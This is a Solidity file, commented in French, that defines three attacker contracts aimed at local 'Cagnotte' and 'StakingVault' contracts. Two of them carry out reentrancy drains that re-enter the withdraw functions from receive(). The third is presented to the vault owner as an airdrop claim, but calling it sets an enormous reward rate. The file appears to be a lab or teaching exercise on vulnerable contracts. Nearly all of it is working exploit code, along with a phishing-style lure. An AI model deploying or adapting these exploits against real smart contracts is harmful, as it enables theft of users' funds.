// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Cagnotte} from "./Cagnotte.sol";
import {StakingVault} from "./RiukStake.sol";

/// @title Attaquant — un contrat malveillant pour attaquer Cagnotte
contract Attaquant {

    Cagnotte cible;
    address public immutable owner;
    constructor(Cagnotte _cible) payable { 
        cible = _cible; 
        owner = msg.sender; 
    }

    function attaquer() external { 
        
        require(address(this).balance > 0, "Pas d'ether pour attaquer");
        cible.deposer{value: 1 ether}();
        cible.retirerTout();
    }

    receive() external payable { 
        if (address(cible).balance >= msg.value) {
            cible.retirerTout();
        }

    }
}

contract AttaquantStake {

    StakingVault immutable cible;
    address public immutable owner;
    constructor(StakingVault _cible) payable { 
        cible = _cible; 
        owner = msg.sender; 
    }

    function attaquer() external { 
        require(msg.sender == owner, "Pas owner");
        require(address(this).balance > 0, "Pas d'ether pour attaquer");
        cible.stake{value: 1 ether}(0 days);
        cible.withdraw();
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable { 
        if (address(cible).balance >= 1 ether)  cible.withdraw();
    }
}

contract AttaquantReward {
    
    StakingVault immutable vault;
    constructor(StakingVault _v) { vault = _v; }

    // Présenté à l'owner comme un airdrop à réclamer
    function reclamerAirdrop() external {
        vault.setRewardRate(1e30);
    }
}

